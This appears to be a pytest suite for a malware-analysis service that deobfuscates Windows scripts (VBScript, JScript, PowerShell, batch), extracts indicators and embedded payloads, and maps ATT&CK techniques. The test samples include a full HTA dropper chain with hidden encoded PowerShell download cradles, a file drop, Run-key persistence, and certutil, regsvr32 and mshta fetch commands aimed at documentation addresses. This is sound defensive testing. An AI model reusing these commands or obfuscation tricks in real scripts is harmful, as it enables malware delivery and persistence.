"""Windows scripts read without being run (``parsing/scripts.py``, ``parsing/script_fold.py``).

Every script here is written for the test and is harmless: the addresses are the ones reserved for documentation
(192.0.2.0/24, example.org), the "program" a script carries is a header and zeroes, and nothing is ever executed.
The page below keeps its code in a procedure nothing calls, so that it would do nothing even if someone opened
it, and the command it "hides" is put together here from pieces, so that no scanner takes this file for the thing
it tests.
"""

from __future__ import annotations

import base64
import gzip
import hashlib
import time

import pytest
from fastapi.testclient import TestClient

from app.parsing import script_fold, scripts
from app.parsing.malware import analyze
from tests.conftest import make_key

PS = "IE" + "X (New-Object Net.Web" + "Client).Download" + "String('http://192.0.2.47/u/s.ps1')"
ENCODED_PS = base64.b64encode(PS.encode("utf-16-le")).decode()
PROGRAM = b"MZ" + bytes(58) + (0x40).to_bytes(4, "little") + b"PE\0\0" + (0x14C).to_bytes(2, "little") + bytes(400)
BLOB = base64.b64encode(PROGRAM).decode()
HTA = f"""<html><head><title>Invoice</title>
<hta:application id="a" windowstate="minimize" showintaskbar="no" border="none" caption="no" />
<script language="VBScript">Sub NeverCalled()
window.resizeTo 0, 0
Dim sh, appdata, x1
Set sh = CreateObject("WScr" & "ipt.Sh" & StrReverse("lle"))
appdata = sh.ExpandEnvironmentStrings("%APPDATA%")
x1 = Chr(112) & "owershell -w hidden -nop -enc "
x1 = x1 & "{ENCODED_PS}"
sh.Run x1, 0, False
Set http = CreateObject("MSXML2.XMLHTTP")
http.Open "GET", Replace("hxxp://192.0.2.47/u/p.bin", "xx", "tt"), False
Set st = CreateObject("ADODB.Stream")
st.SaveToFile appdata & "\\Microsoft\\upd.exe", 2
sh.RegWrite "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater", appdata & "\\Microsoft\\upd.exe"
ExecuteGlobal StrReverse(")(esolc.wodniw")
payload = "{BLOB}"
sh.Run "certutil -decode %TEMP%\\a.txt %APPDATA%\\Microsoft\\upd.exe", 0, True
End Sub</script>
<script language="JScript">function neverCalled() {{
var u = String.fromCharCode(104,116,116,112) + "://example.org/" + "beacon";
window.close();
}}</script>
</head><body></body></html>
""".encode()


def encode_script(plain: str) -> str:
    """A script as the Script Encoder writes it: the tables of the decoder, read the other way."""
    out = []
    index = -1
    for char in plain:
        code = ord(char)
        escape = {"\n": "@&", "\r": "@#", ">": "@*", "<": "@!", "@": "@$"}.get(char)
        if code < 128:
            index += 1
        if escape:
            out.append(escape)
            continue
        if code == 9 or 31 < code < 128:
            turn = int(scripts._TURNS[index % 64])  # noqa: SLF001 - the table under test
            written = next(
                c
                for c in range(9, 128)
                if c not in (60, 62, 64) and scripts._ENCODED[(c - 9) * 3 + turn] == code  # noqa: SLF001
            )
            out.append(chr(written))
        else:
            out.append(char)
    return "#@~^AAAAAA==" + "".join(out) + "AAAAAA==^#~@"


# --------------------------------------------------------------------------- #
# Folding                                                                     #
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize(
    ("language", "source", "expected"),
    [
        ("vbscript", "x = Chr(104) & Chr(&H69) & ChrW(33)", 'x = "hi!"'),
        (
            "vbscript",
            'x = StrReverse("cba") & Mid("zzdef", 3) & Left("ghXX", 2) & Right("XXij", 2)',
            'x = "abcdefghij"',
        ),
        (
            "vbscript",
            'x = Replace("a-b-c", "-", "") & Join(Array("d", "e"), "") & Split("x,f", ",")(1)',
            'x = "abcdef"',
        ),
        ("vbscript", "x = Chr(60 + 5) & Chr(132 \\ 2) & Chr(201 Mod 134) & Chr(7 Xor 67)", 'x = "ABCD"'),
        ("vbscript", 'x = LCase("AB") & UCase("cd") & String(2, "e") & Space(1) & "f"', 'x = "abCDee f"'),
        ("vbscript", 'x = "a" & vbCrLf & "b"', 'x = "a" & vbCrLf & "b"'),
        ("jscript", "var x = 'a' + \"b\" + String.fromCharCode(99, 0x64);", 'var x = "abcd";'),
        ("jscript", 'var x = "dcba".split("").reverse().join("") + ["e", "f"].join("");', 'var x = "abcdef";'),
        (
            "jscript",
            "var x = unescape('%61%u0062') + '\\x63\\u0064' + 'XeX'.replace('X', '').substr(0, 1);",
            'var x = "abcde";',
        ),
        ("jscript", "var x = atob('YWJj') + 'd'.concat('e') + 'xyz'.charAt(2).toUpperCase();", 'var x = "abcdeZ";'),
        ("powershell", "$x = 'a' + \"b\" + [char]99 + [char]0x64", "$x = 'abcd'"),
        ("powershell", "$x = \"{1}{0}{2}\" -f 'b','a','c'", "$x = 'abc'"),
        ("powershell", "$x = -join ('a','b') ; $y = ('c','d') -join '-'", "$x = 'ab' ; $y = 'c-d'"),
        ("powershell", "$x = 'aXb'.Replace('X','') + ('cYd' -replace 'Y','')", "$x = 'abcd'"),
        (
            "powershell",
            "$x = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('YWJj'))",
            "$x = 'abc'",
        ),
        (
            "powershell",
            "$x = [System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String('YQBiAA=='))",
            "$x = 'ab'",
        ),
    ],
)
def test_a_constant_expression_is_worked_out(language, source, expected):
    assert script_fold.fold(source, language).text == expected


@pytest.mark.parametrize(
    ("language", "source"),
    [
        # What the text alone does not say stays as written.
        ("vbscript", 'x = sh.ExpandEnvironmentStrings("%TEMP%")'),
        ("vbscript", "x = Chr(n) & unknown"),
        ("vbscript", 'x = InputBox("name")'),
        ("jscript", 'var x = "a" + foo.bar() + document.title;'),
        ("jscript", 'var x = "abc".charCodeAt(0) + 1;'),
        ("jscript", 'var x = "a" + "b".link("c");'),
        ("powershell", "$x = (Get-Date).ToString() + $env:TEMP"),
        ("powershell", "$x = 'a' -replace '(a)+','$1b'"),
        ("powershell", '$x = "$name here"'),
    ],
)
def test_what_is_not_constant_is_left_as_written(language, source):
    assert script_fold.fold(source, language).text == source


def test_a_name_stands_for_its_value_only_after_its_last_assignment():
    source = 'x = "pow"\nx = x & "er"\nx = x & "shell"\nsh.Run x & " -c 1", 0\ny = "a"\ny = "b"\nsh.Run y\n'
    folded = script_fold.fold(source, "vbscript")
    assert folded.text.split("\n")[3] == 'sh.Run "powershell -c 1", 0'
    # Appends are kept as written (the name is not yet its whole value there); a name given two values is none.
    assert folded.text.split("\n")[1] == 'x = x & "er"' and folded.text.split("\n")[6] == "sh.Run y"
    assert folded.constants == {"x": "powershell"}
    early = script_fold.fold('sh.Run x\nx = "late"\n', "vbscript")
    assert early.text.startswith("sh.Run x\n")


def test_the_lines_keep_their_numbers_and_the_text_run_as_code_is_found():
    source = 'a = "x" & _\n  "y" & _\n  "z"\nExecuteGlobal StrReverse(")1(ohcE.tpircSW")\nb = 1\n'
    folded = script_fold.fold(source, "vbscript")
    assert folded.text.count("\n") == source.count("\n")
    assert folded.text.split("\n")[3] == 'ExecuteGlobal "WScript.Echo(1)"'
    assert [code for _offset, code in folded.code] == ["WScript.Echo(1)"]
    assert [(held.line, held.techniques) for held in folded.folds] == [(1, ("joined",)), (4, ("StrReverse",))]
    js = script_fold.fold('eval("al" + "ert(1)"); new Function("return " + "2")();', "jscript")
    assert [code for _offset, code in js.code] == ["alert(1)", "return 2"]
    ps = script_fold.fold("& ('ie'+'x') ('Get-'+'Date')\nIEX ('Get-Item .')\n'Get-Host' | iex\n", "powershell")
    assert [code for _offset, code in ps.code] == ["Get-Date", "Get-Item .", "Get-Host"]


def test_folding_is_bounded():
    began = time.monotonic()
    chain = "x = " + " & ".join(f"Chr({65 + n % 26})" for n in range(50000))
    assert len(script_fold.fold(chain, "vbscript").text) == len('x = ""') + 50000
    deep = "x = " + "(" * 30000 + '"a"' + ")" * 30000
    assert script_fold.fold(deep, "vbscript").text == deep  # too deep to work out: left as written, not raised
    huge = 'x = String(900000000, "a") & Space(900000000)'
    assert script_fold.fold(huge, "vbscript").text == huge
    assert script_fold.fold('$x = "a" * 2000000000', "powershell").text == '$x = "a" * 2000000000'
    assert time.monotonic() - began < 20


# --------------------------------------------------------------------------- #
# The Script Encoder, batch files, commands                                   #
# --------------------------------------------------------------------------- #
def test_an_encoded_script_is_decoded():
    plain = 'Set s = CreateObject("WScript.Shell")\r\ns.Run "calc <a@b>", 0 \' tab\there\r\n'
    assert scripts.decode_encoded(encode_script(plain)) == plain
    assert scripts.decode_encoded("no encoded block here") is None
    found = scripts.analyse(encode_script(plain).encode(), "run.vbe")
    assert found["kind"] == "vbe" and found["scripts"][0]["encoded"] is True
    assert found["scripts"][0]["decoded"].startswith('Set s = CreateObject("WScript.Shell")')
    assert {"encoded-script", "starts-program"} <= {item["id"] for item in found["behaviours"]}
    assert found["layers"][0]["techniques"] == ["Script Encoder"] and "T1027" in [a["id"] for a in found["attack"]]


def test_a_batch_file_loses_its_carets_and_gains_its_variables():
    source = (
        '@echo off\nset a=pow\nset "b=ershell"\n%a%%b% -w hidden -c 1\n'
        "cer^tu^til -urlcache -f http://192.0.2.4/x x\nset c=abcdef\necho %c:~1,3% %c:cd=-% %unknown%\n"
    )
    text, folds = scripts.fold_batch(source)
    lines = text.split("\n")
    assert lines[3] == "powershell -w hidden -c 1" and lines[4].startswith("certutil -urlcache")
    assert lines[6] == "echo bcd ab-ef %unknown%" and len(lines) == len(source.split("\n"))
    assert [held.line for held in folds] == [4, 5, 7]
    found = scripts.analyse(source.encode(), "run.cmd")
    assert found["kind"] == "bat"
    assert [(c["program"], c["flags"]) for c in found["commands"]] == [
        ("powershell", ["hidden window"]),
        ("certutil", ["downloads"]),
    ]
    assert {"kind": "url", "value": "http://192.0.2.4/x", "line": 5} in found["iocs"]


def test_a_command_line_is_read_for_what_it_starts():
    command = scripts.read_command(
        f'"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -NoP -W Hidden -ep bypass -e {ENCODED_PS}'
    )
    assert command["program"] == "powershell" and command["decoded"] == PS
    assert command["flags"] == ["hidden window", "no profile", "execution policy bypassed", "encoded command"]
    assert scripts.read_command('cmd.exe /c "whoami /all"')["decoded"] == "whoami /all"
    assert scripts.read_command("mshta vbscript:Execute(1)")["flags"] == ["runs a script from its command line"]
    assert scripts.read_command("regsvr32 /s /u /i:http://192.0.2.1/a.sct scrobj.dll")["flags"] == ["loads a scriptlet"]
    assert scripts.read_command("schtasks /create /tn x /tr y")["flags"] == ["creates a task"]
    assert scripts.read_command("%COMSPEC% /c dir")["program"] == "cmd"
    # A sentence is not a command, and a name that only starts like a program is not one.
    assert scripts.read_command("powershell is a shell") is not None  # it begins as one: the analyst sees it
    assert scripts.read_command("the command powershell") is None
    assert scripts.read_command("regedit32 /x") is None and scripts.read_command("network down") is None


# --------------------------------------------------------------------------- #
# What a file is                                                              #
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize(
    ("name", "text", "kind"),
    [
        ("a.hta", "<html><script>var x = 1;</script></html>", "hta"),
        ("renamed.txt", '<html><HTA:APPLICATION border="none"><script>x()</script></html>', "hta"),
        ("a.vbs", "x = 1", "vbs"),
        ("no-extension", 'Set s = CreateObject("WScript.Shell")\nDim x\ns.Run "calc"\n', "vbs"),
        ("no-extension", 'var s = new ActiveXObject("WScript.Shell"); function f() {}', "js"),
        ("a.js", "var x = 1;", "js"),
        ("job.wsf", '<job id="a"><script language="VBScript">WScript.Echo 1</script></job>', "wsf"),
        (
            "x.sct",
            '<scriptlet><registration progid="a"><script language="JScript">var a;</script></registration></scriptlet>',
            "sct",
        ),
        ("no-extension", "param($a)\nNew-Object Net.WebClient\n$env:TEMP\nGet-Process\n", "ps1"),
        ("no-extension", "@echo off\nsetlocal\nif exist a goto :b\n", "bat"),
        ("x.jse", "#@~^AAAAAA==abcAAAAAA==^#~@", "jse"),
        # What is not a Windows script.
        ("page.html", "<html><script>var x = 1; function f(){}</script></html>", None),
        ("notes.txt", "The function of this var is to create objects for everyone.", None),
        ("run.sh", "#!/bin/sh\necho 1\n", None),
        ("data.xml", '<?xml version="1.0"?><a><b/></a>', None),
    ],
)
def test_the_kind_of_a_script_is_told_by_its_content_then_by_its_name(name, text, kind):
    found = scripts.analyse(text.encode(), name)
    assert (found["kind"] if found else None) == kind
    if found:
        assert found["label"] == scripts.KINDS[kind]


def test_a_script_ends_at_its_end_tag_however_the_tag_is_written():
    page = (
        '<html><hta:application><script language="VBScript">\nx = Chr(65)\n</SCRIPT\t\n data-a="b">'
        '<p>not script</p><script language="JScript">\nvar y = "c" + "d";\n</script >after</html>'
    )
    found = scripts.analyse(page.encode(), "a.hta")
    assert [(item["languageLabel"], item["source"]) for item in found["scripts"]] == [
        ("VBScript", "\nx = Chr(65)\n"),
        ("JScript", '\nvar y = "c" + "d";\n'),
    ]


def test_a_program_an_image_and_an_empty_file_are_not_scripts():
    assert scripts.analyse(PROGRAM, "a.exe") is None and scripts.analyse(b"", "a.bin") is None
    assert scripts.analyse(b"\x89PNG\r\n\x1a\n" + bytes(range(256)) * 8, "a.png") is None
    assert analyze(PROGRAM, "a.exe")["script"] is None and analyze(PROGRAM)["type"]["id"] == "pe32"


def test_an_hta_appended_to_another_file_is_found():
    image = b"\x89PNG\r\n\x1a\n" + bytes(range(256)) * 40
    page = (
        b'<html><hta:application windowstate="minimize"><script language="VBScript">'
        b'CreateObject("WScript.Shell").Run "calc", 0</script></html>'
    )
    found = scripts.analyse(image + page, "photo.png")
    assert found["kind"] == "hta" and found["appended"] == len(image) and "appended" in found["label"]
    assert "starts-program" in [item["id"] for item in found["behaviours"]] and found["notes"]
    whole = analyze(image + page, "photo.png")
    assert whole["type"]["id"] == "png" and whole["script"]["kind"] == "hta"  # it stays the image it also is


# --------------------------------------------------------------------------- #
# A whole HTA                                                                 #
# --------------------------------------------------------------------------- #
def test_an_hta_is_read_down_to_what_it_does():
    found = scripts.analyse(HTA, "invoice.hta")
    assert found["kind"] == "hta" and found["severity"] == "high" and found["obfuscated"] is True
    hidden = {item["name"]: item["value"] for item in found["attributes"] if item["hides"]}
    assert hidden == {"windowstate": "minimize", "showintaskbar": "no", "border": "none", "caption": "no"}

    by_n = {script["n"]: script for script in found["scripts"]}
    assert [(s["languageLabel"], s["line"], s["origin"], s["parent"]) for s in found["scripts"]] == [
        ("VBScript", 3, "", None),
        ("JScript", 20, "", None),
        ("VBScript", 16, "Execute", 1),
        ("PowerShell", 10, "-EncodedCommand", 1),
    ]
    decoded = by_n[1]["decoded"].split("\n")
    assert decoded[3] == 'Set sh = CreateObject("WScript.Shell")'
    assert decoded[7].startswith('sh.Run "powershell -w hidden -nop -enc SQBF') and decoded[7].endswith('", 0, False')
    assert decoded[9] == 'http.Open "GET", "http://192.0.2.47/u/p.bin", False'
    assert by_n[1]["source"].split("\n")[3].endswith('StrReverse("lle"))')  # as written is kept beside it
    assert [8, 7, len(decoded[7]) - len(", 0, False")] in by_n[1]["marks"]
    assert by_n[2]["decoded"].split("\n")[1] == 'var u = "http://example.org/beacon";'
    assert by_n[3]["source"] == "window.close()" and by_n[4]["source"] == PS

    behaviours = {(item["id"], item["line"]) for item in found["behaviours"]}
    assert {
        ("starts-program", 10),
        ("downloads", 11),
        ("writes-file", 14),
        ("run-key", 15),
        ("registry-write", 15),
        ("runs-text", 16),
        ("hta-hidden", 2),
        ("hidden-window", 4),
        ("hidden-window", 10),
        ("certutil", 18),
        ("closes-window", 22),
    } <= behaviours
    # What the encoded command does is found too, on the line that carries it.
    assert ("downloads", 10) in behaviours and ("runs-text", 10) in behaviours
    severities = [item["severity"] for item in found["behaviours"]]
    assert severities == sorted(severities, key=["high", "medium", "info"].index)

    assert [(c["program"], c["line"], c["flags"]) for c in found["commands"]] == [
        ("powershell", 10, ["hidden window", "no profile", "encoded command"]),
        ("certutil", 18, ["decodes a file"]),
    ]
    assert found["commands"][0]["decoded"] == PS
    assert found["payloads"] == [
        {
            "script": 1,
            "line": 17,
            "encoding": "Base64",
            "size": len(PROGRAM),
            "sha256": hashlib.sha256(PROGRAM).hexdigest(),
            "type": {"id": "pe32", "label": "PE32 executable, Intel 80386"},
            "name": "payload-1-line-17.exe",
        }
    ]
    assert [(meta["name"], data) for meta, data in scripts.payloads(HTA, "invoice.hta")] == [
        ("payload-1-line-17.exe", PROGRAM)
    ]
    techniques = [item["id"] for item in found["attack"]]
    assert {"T1218.005", "T1059.005", "T1059.007", "T1059.001", "T1027", "T1105", "T1547.001", "T1564.003"} <= set(
        techniques
    )
    assert all(item["name"] for item in found["attack"]) and len(techniques) == len(set(techniques))
    assert {(i["kind"], i["value"], i["line"]) for i in found["iocs"]} == {
        ("url", "http://192.0.2.47/u/p.bin", 12),
        ("url", "http://192.0.2.47/u/s.ps1", 10),
        ("url", "http://example.org/beacon", 21),
    }
    layers = [(layer["line"], layer["techniques"]) for layer in found["layers"]]
    assert (
        (6, ["StrReverse"]) in layers
        and (10, ["-EncodedCommand"]) in layers
        and (21, ["String.fromCharCode"]) in layers
    )
    assert next(layer for layer in found["layers"] if layer["line"] == 12)["after"] == "http://192.0.2.47/u/p.bin"


def test_the_indicators_of_a_decoded_script_join_those_of_the_sample():
    whole = analyze(HTA, "invoice.hta")
    assert whole["type"] == {"id": "hta", "label": "HTML Application (HTA)"}
    urls = {item["value"]: item for item in whole["iocs"] if item["kind"] == "url"}
    # Written in clear nowhere in the file: only the decoding shows them.
    assert urls["http://192.0.2.47/u/s.ps1"]["decoded"] is True and urls["http://192.0.2.47/u/s.ps1"]["line"] == 10
    assert urls["http://192.0.2.47/u/p.bin"]["decoded"] is True and urls["http://example.org/beacon"]["decoded"] is True
    assert b"s.ps1" not in HTA and b"example.org/beacon" not in HTA


def test_payloads_are_found_reversed_compressed_and_in_hexadecimal():
    filler = b"".join(hashlib.sha256(bytes([n])).digest() for n in range(94))[:3000]  # it does not pack to nothing
    packed = base64.b64encode(gzip.compress(PROGRAM + filler)).decode()
    source = (
        'Dim a, b, c, d\nSet s = CreateObject("WScript.Shell")\n'
        f'a = StrReverse("{BLOB[::-1]}")\n'
        f'b = "{(b"PK" + bytes([3, 4]) + bytes(300)).hex()}"\n'
        f'c = "{packed}"\n'
        f'd = "{base64.b64encode(b"just a long sentence of plain text, repeated. " * 8).decode()}"\n'
        f'e = "{BLOB}"\n'
    )
    found = scripts.analyse(source.encode(), "drop.vbs")
    assert [(p["line"], p["encoding"], p["type"]["id"]) for p in found["payloads"]] == [
        (3, "Base64", "pe32"),
        (4, "hexadecimal", "zip"),
        (5, "Base64, compressed", "pe32"),
    ]  # plain text behind Base64 is no payload, and the same program twice is one
    assert found["payloads"][2]["size"] == len(PROGRAM) + 3000


def test_a_script_behind_base64_is_read_as_a_script():
    inner = 'Set s = CreateObject("WScript.Shell")\ns.Run "mshta http://192.0.2.9/next.hta", 0\n' * 3
    packed = base64.b64encode(inner.encode()).decode()
    source = f'Dim x\nSet fso = CreateObject("Scripting.FileSystemObject")\nx = "{packed}"\n'
    found = scripts.analyse(source.encode(), "stage.vbs")
    child = found["scripts"][1]
    assert (child["parent"], child["origin"], child["language"], child["line"]) == (1, "Base64", "vbscript", 3)
    # What a script inside a script does is on the line of the file that carries it; its own line is kept beside.
    assert {
        (item["id"], item["line"], item["scriptLine"]) for item in found["behaviours"] if item["id"] == "mshta"
    } == {
        ("mshta", 3, 2),
        ("mshta", 3, 4),
        ("mshta", 3, 6),
    }
    assert {"kind": "url", "value": "http://192.0.2.9/next.hta", "line": 3} in found["iocs"]


def test_the_analysis_is_bounded():
    began = time.monotonic()
    many = "\n".join(f'v{n} = "a" & "b{n}"' for n in range(20000)) + '\nSet s = CreateObject("WScript.Shell")\n'
    found = scripts.analyse(many.encode(), "many.vbs")
    assert len(found["layers"]) == scripts.LAYERS_MAX and any("decoding steps" in note for note in found["notes"])
    nested = 'Set s = CreateObject("WScript.Shell")\nDim x\n' + "Execute " + '"Execute ""' * 3 + "x = 1" + '"""' * 3
    assert len(scripts.analyse(nested.encode(), "nest.vbs")["scripts"]) <= scripts.SCRIPTS_MAX
    large = ('Set s = CreateObject("WScript.Shell")\nDim x\n' + "'" + "a" * (scripts.TEXT_MAX + 100)).encode()
    assert any("were read as script" in note for note in scripts.analyse(large, "large.vbs")["notes"])
    stored = scripts.analyse(('x = "' + "a" * 300000 + '"\n').encode(), "long.vbs")["scripts"][0]
    assert len(stored["source"]) == scripts.SOURCE_STORED and stored["truncated"] is True
    assert time.monotonic() - began < 30


# --------------------------------------------------------------------------- #
# Through the API: the payloads become samples                                #
# --------------------------------------------------------------------------- #
def test_an_uploaded_hta_shows_its_scripts_and_its_payload_is_a_sample_of_the_incident(admin: TestClient):
    key = make_key(admin, roles=["analyst"])
    assert admin.post("/api/incidents", headers=key, json={"id": "s1", "name": "s1", "data": {}}).status_code == 201
    sent = admin.post("/api/incidents/s1/samples", headers=key, files={"file": ("invoice.hta", HTA)})
    assert sent.status_code == 201, sent.text
    sha, inner = hashlib.sha256(HTA).hexdigest(), hashlib.sha256(PROGRAM).hexdigest()
    detail = admin.get(f"/api/samples/{sha}", headers=key).json()
    assert detail["type"]["id"] == "hta" and detail["analysis"]["analysisVersion"] == 3
    assert detail["analysis"]["script"]["severity"] == "high" and len(detail["analysis"]["script"]["scripts"]) == 4

    # The program the script carries is a sample too, taken out of it, in the same incident.
    refs = admin.get("/api/incidents/s1", headers=key).json()["data"]["malware"]["samples"]
    assert [(ref["sha256"], ref["fileName"]) for ref in refs] == [
        (sha, "invoice.hta"),
        (inner, "payload-1-line-17.exe"),
    ]
    assert refs[1]["origin"] == "script invoice.hta (line 17, Base64)"
    shown = admin.get(f"/api/artifacts/file-{sha}", headers=key).json()
    assert [(child["relation"], child["id"]) for child in shown["children"]] == [("embedded", f"file-{inner}")]
    assert admin.get(f"/api/samples/{inner}", headers=key).json()["type"]["id"] == "pe32"

    # On its own, and analysed again: the payload is kept once.
    alone = admin.post("/api/artifacts/files", headers=key, files={"file": ("copy.hta", HTA)})
    assert alone.status_code == 201
    again = admin.post(f"/api/samples/{sha}/reanalyse", headers=key)
    assert again.status_code == 200 and again.json()["analysis"]["script"]["kind"] == "hta"
    children = admin.get(f"/api/artifacts/file-{sha}", headers=key).json()["children"]
    assert len(children) == 1


def test_a_sample_analysed_before_scripts_were_read_gains_them_when_analysed_again(admin: TestClient):
    from app.core.db import SessionLocal
    from app.core.models import Sample

    key = make_key(admin, roles=["analyst"])
    source = f'Dim p\nSet s = CreateObject("WScript.Shell")\np = "{BLOB}"\ns.Run "calc", 0\n'.encode()
    plain = b"Set nothing = here\n"
    assert admin.post("/api/artifacts/files", headers=key, files={"file": ("old.vbs", source)}).status_code == 201
    sha = hashlib.sha256(source).hexdigest()
    with SessionLocal() as db:  # as an older release left it: no script, and no payload taken out
        row = db.get(Sample, sha)
        row.analysis = {**analyze(plain), "hashes": row.analysis["hashes"], "analysisVersion": 2}
        row.type_id, row.type_label = "text", "ASCII text"
        db.commit()
    admin.delete(f"/api/artifacts/file-{hashlib.sha256(PROGRAM).hexdigest()}", headers=key)
    again = admin.post(f"/api/samples/{sha}/reanalyse", headers=key).json()
    assert again["type"]["id"] == "vbs" and again["analysis"]["script"]["payloads"][0]["type"]["id"] == "pe32"
    children = admin.get(f"/api/artifacts/file-{sha}", headers=key).json()["children"]
    assert [child["relation"] for child in children] == ["embedded"]
